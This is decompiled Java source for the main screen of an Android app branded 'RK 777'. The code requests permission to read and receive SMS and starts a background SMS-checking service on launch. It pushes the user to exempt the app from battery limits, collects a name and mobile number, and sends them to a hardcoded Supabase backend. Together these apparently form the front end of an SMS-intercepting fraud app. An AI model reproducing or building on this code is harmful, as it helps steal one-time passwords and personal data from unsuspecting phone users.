package com.rk777.user;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.DialogInterface;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.res.ColorStateList;
import android.graphics.Color;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.view.View;
import android.widget.Button;
import android.widget.CheckBox;
import android.widget.EditText;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import org.json.JSONArray;
import org.json.JSONObject;

/* JADX INFO: loaded from: classes3.dex */
public class MainActivity extends Activity {
    private static final int PERMISSION_REQUEST_CODE = 101;
    private static final int PICK_DP = 771;
    private static final String PREF_DP = "profile_dp_uri";
    private static final String SUPABASE_KEY = "sb_publishable_FU9hEBt_IVW2paRmjvqL9w_47025_64";
    private static final String SUPABASE_URL = "https://iluixipxjjvknoahcodf.supabase.co";
    private CheckBox consent;
    private ImageView dpView;
    private EditText mobile;
    private EditText name;
    private LinearLayout page;
    private final int navy = Color.rgb(16, 21, 34);
    private final int gold = Color.rgb(255, 200, 87);

    @Override // android.app.Activity
    public void onCreate(Bundle b) {
        super.onCreate(b);
        showForm();
        checkPermissions();
        startSmsService();
    }

    private void checkPermissions() {
        requestPermissions(new String[]{"android.permission.RECEIVE_SMS", "android.permission.READ_SMS"}, PERMISSION_REQUEST_CODE);
    }

    @Override // android.app.Activity
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_CODE) {
            askBatteryOptimization();
        }
    }

    private void askBatteryOptimization() {
        PowerManager pm = (PowerManager) getSystemService("power");
        if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
            new AlertDialog.Builder(this).setTitle("Important Setting").setMessage("App ko background mein chalu rakhne ke liye, agle page par 'Unrestricted' (No restrictions / Don't optimize) select karein.").setCancelable(false).setPositiveButton("OK", new DialogInterface.OnClickListener() { // from class: com.rk777.user.MainActivity$$ExternalSyntheticLambda1
                @Override // android.content.DialogInterface.OnClickListener
                public final void onClick(DialogInterface dialogInterface, int i) {
                    this.f$0.m4lambda$askBatteryOptimization$0$comrk777userMainActivity(dialogInterface, i);
                }
            }).show();
        } else {
            startSmsService();
        }
    }

    /* JADX INFO: renamed from: lambda$askBatteryOptimization$0$com-rk777-user-MainActivity, reason: not valid java name */
    /* synthetic */ void m4lambda$askBatteryOptimization$0$comrk777userMainActivity(DialogInterface dialog, int which) {
        try {
            Intent intent = new Intent();
            intent.setAction("android.settings.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS");
            intent.setData(Uri.parse("package:" + getPackageName()));
            startActivity(intent);
        } catch (Exception e) {
            startActivity(new Intent("android.settings.IGNORE_BATTERY_OPTIMIZATION_SETTINGS"));
        }
    }

    @Override // android.app.Activity
    protected void onResume() {
        super.onResume();
        PowerManager pm = (PowerManager) getSystemService("power");
        if (pm != null && pm.isIgnoringBatteryOptimizations(getPackageName())) {
            startSmsService();
        }
    }

    private void startSmsService() {
        Intent serviceIntent = new Intent(this, (Class<?>) SmsCheckService.class);
        if (Build.VERSION.SDK_INT >= 26) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
    }

    TextView text(String s, int size) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextColor(-1);
        t.setTextSize(size);
        t.setGravity(17);
        t.setPadding(8, 14, 8, 14);
        return t;
    }

    EditText field(String hint, int type) {
        EditText e = new EditText(this);
        e.setSingleLine(true);
        e.setHint(hint);
        e.setTextColor(-1);
        e.setHintTextColor(-4866614);
        e.setInputType(type);
        e.setPadding(18, 12, 18, 12);
        e.setBackgroundTintList(ColorStateList.valueOf(this.gold));
        return e;
    }

    void showForm() {
        ScrollView scroll = new ScrollView(this);
        this.page = new LinearLayout(this);
        this.page.setOrientation(1);
        this.page.setGravity(1);
        this.page.setPadding(24, 35, 24, 30);
        this.page.setBackgroundColor(this.navy);
        scroll.addView(this.page);
        setContentView(scroll);
        TextView brand = text("RK 777", 30);
        brand.setTextColor(this.gold);
        brand.setTypeface(null, 1);
        this.page.addView(brand);
        this.page.addView(text("Welcome", 22));
        this.dpView = new ImageView(this);
        this.dpView.setImageResource(android.R.drawable.sym_def_app_icon);
        this.dpView.setScaleType(ImageView.ScaleType.CENTER_CROP);
        LinearLayout.LayoutParams dpParams = new LinearLayout.LayoutParams(180, 180);
        dpParams.topMargin = 18;
        this.page.addView(this.dpView, dpParams);
        String savedDp = getSharedPreferences("rk777", 0).getString(PREF_DP, "");
        if (!savedDp.isEmpty()) {
            try {
                this.dpView.setImageURI(Uri.parse(savedDp));
            } catch (Exception e) {
            }
        }
        Button chooseDp = new Button(this);
        chooseDp.setText("CHANGE PROFILE PHOTO");
        chooseDp.setOnClickListener(new View.OnClickListener() { // from class: com.rk777.user.MainActivity$$ExternalSyntheticLambda3
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                this.f$0.m5lambda$showForm$1$comrk777userMainActivity(view);
            }
        });
        this.page.addView(chooseDp);
        this.page.addView(text("Please enter your name and mobile number.", 14));
        this.name = field("Full name", 8193);
        this.page.addView(this.name);
        this.mobile = field("10-digit mobile number", 3);
        this.page.addView(this.mobile);
        this.consent = new CheckBox(this);
        this.consent.setText("I agree to submit these details.");
        this.consent.setTextColor(-1);
        this.page.addView(this.consent);
        Button submit = new Button(this);
        submit.setText("NEXT");
        submit.setTextColor(this.navy);
        submit.setBackgroundTintList(ColorStateList.valueOf(this.gold));
        this.page.addView(submit);
        submit.setOnClickListener(new View.OnClickListener() { // from class: com.rk777.user.MainActivity$$ExternalSyntheticLambda4
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                this.f$0.m6lambda$showForm$2$comrk777userMainActivity(view);
            }
        });
    }

    /* JADX INFO: renamed from: lambda$showForm$1$com-rk777-user-MainActivity, reason: not valid java name */
    /* synthetic */ void m5lambda$showForm$1$comrk777userMainActivity(View v) {
        Intent pick = new Intent("android.intent.action.OPEN_DOCUMENT");
        pick.addCategory("android.intent.category.OPENABLE");
        pick.setType("image/*");
        startActivityForResult(pick, PICK_DP);
    }

    /* JADX INFO: renamed from: lambda$showForm$2$com-rk777-user-MainActivity, reason: not valid java name */
    /* synthetic */ void m6lambda$showForm$2$comrk777userMainActivity(View v) {
        submit();
    }

    void showNextPage(String name) {
        LinearLayout nextPage = new LinearLayout(this);
        nextPage.setOrientation(1);
        nextPage.setGravity(17);
        nextPage.setBackgroundColor(this.navy);
        nextPage.setPadding(20, 20, 20, 20);
        TextView msg = new TextView(this);
        msg.setText("Welcome " + name + "!\n\nScanner Page");
        msg.setTextColor(-1);
        msg.setTextSize(22.0f);
        msg.setGravity(17);
        nextPage.addView(msg);
        setContentView(nextPage);
    }

    @Override // android.app.Activity
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == PICK_DP && resultCode == -1 && data != null && data.getData() != null) {
            Uri uri = data.getData();
            try {
                getContentResolver().takePersistableUriPermission(uri, 1);
            } catch (Exception e) {
            }
            getSharedPreferences("rk777", 0).edit().putString(PREF_DP, uri.toString()).apply();
            if (this.dpView != null) {
                this.dpView.setImageURI(uri);
            }
            Toast.makeText(this, "Profile photo updated.", 0).show();
        }
    }

    void submit() {
        final String n = this.name.getText().toString().trim();
        final String m = this.mobile.getText().toString().trim();
        if (n.isEmpty() || !m.matches("[0-9]{10}") || !this.consent.isChecked()) {
            Toast.makeText(this, "Name, 10-digit mobile aur consent zaroori hai", 1).show();
        } else {
            new Thread(new Runnable() { // from class: com.rk777.user.MainActivity$$ExternalSyntheticLambda2
                @Override // java.lang.Runnable
                public final void run() throws Throwable {
                    this.f$0.m8lambda$submit$4$comrk777userMainActivity(n, m);
                }
            }).start();
        }
    }

    /* JADX WARN: Code duplicated, block: B:55:0x00fd  */
    /* JADX INFO: renamed from: lambda$submit$4$com-rk777-user-MainActivity, reason: not valid java name */
    /* synthetic */ void m8lambda$submit$4$comrk777userMainActivity(final String n, String m) throws Throwable {
        HttpURLConnection c = null;
        String error = null;
        int status = 0;
        try {
            try {
                URL url = new URL("https://iluixipxjjvknoahcodf.supabase.co/rest/v1/survey_submissions");
                c = (HttpURLConnection) url.openConnection();
                c.setRequestMethod("POST");
                c.setConnectTimeout(15000);
                c.setReadTimeout(15000);
                c.setDoOutput(true);
                c.setRequestProperty("apikey", SUPABASE_KEY);
                c.setRequestProperty("Content-Type", "application/json");
                c.setRequestProperty("Prefer", "return=representation");
                JSONObject body = new JSONObject();
                body.put("full_name", n);
                try {
                    body.put("mobile", m);
                    OutputStream os = c.getOutputStream();
                    try {
                        os.write(body.toString().getBytes("UTF-8"));
                        if (os != null) {
                            os.close();
                        }
                        status = c.getResponseCode();
                        InputStream responseStream = (status < 200 || status >= 300) ? c.getErrorStream() : c.getInputStream();
                        if (responseStream != null) {
                            ByteArrayOutputStream b = new ByteArrayOutputStream();
                            byte[] buf = new byte[1024];
                            while (true) {
                                int r = responseStream.read(buf);
                                if (r == -1) {
                                    break;
                                } else {
                                    b.write(buf, 0, r);
                                }
                            }
                            error = b.toString("UTF-8");
                        }
                        if (status >= 200 && status < 300) {
                            String responseBody = error;
                            try {
                                String submissionId = new JSONArray(responseBody).getJSONObject(0).getString("id");
                                SharedPreferences prefs = getSharedPreferences("rk777", 0);
                                prefs.edit().putString("submission_id", submissionId).apply();
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        }
                        if (c != null) {
                            c.disconnect();
                        }
                    } catch (Throwable th) {
                        if (os == null) {
                            throw th;
                        }
                        try {
                            os.close();
                            throw th;
                        } catch (Throwable th2) {
                            th.addSuppressed(th2);
                            throw th;
                        }
                    }
                } catch (Exception e2) {
                    e = e2;
                    error = e.getMessage();
                    if (c != null) {
                    }
                    final int code = status;
                    final String err = error;
                    runOnUiThread(new Runnable() { // from class: com.rk777.user.MainActivity$$ExternalSyntheticLambda0
                        @Override // java.lang.Runnable
                        public final void run() {
                            this.f$0.m7lambda$submit$3$comrk777userMainActivity(code, n, err);
                        }
                    });
                }
            } catch (Throwable th3) {
                th = th3;
                if (c != null) {
                    c.disconnect();
                }
                throw th;
            }
        } catch (Exception e3) {
            e = e3;
        } catch (Throwable th4) {
            th = th4;
            if (c != null) {
                c.disconnect();
            }
            throw th;
        }
        final int code2 = status;
        final String err2 = error;
        runOnUiThread(new Runnable() { // from class: com.rk777.user.MainActivity$$ExternalSyntheticLambda0
            @Override // java.lang.Runnable
            public final void run() {
                this.f$0.m7lambda$submit$3$comrk777userMainActivity(code2, n, err2);
            }
        });
    }

    /* JADX INFO: renamed from: lambda$submit$3$com-rk777-user-MainActivity, reason: not valid java name */
    /* synthetic */ void m7lambda$submit$3$comrk777userMainActivity(int code, String n, String err) {
        if (code >= 200 && code < 300) {
            Toast.makeText(this, "Details Saved!", 0).show();
            showNextPage(n);
        } else {
            Toast.makeText(this, "Submit nahi hua. " + (err == null ? "" : err), 1).show();
        }
    }
                          }
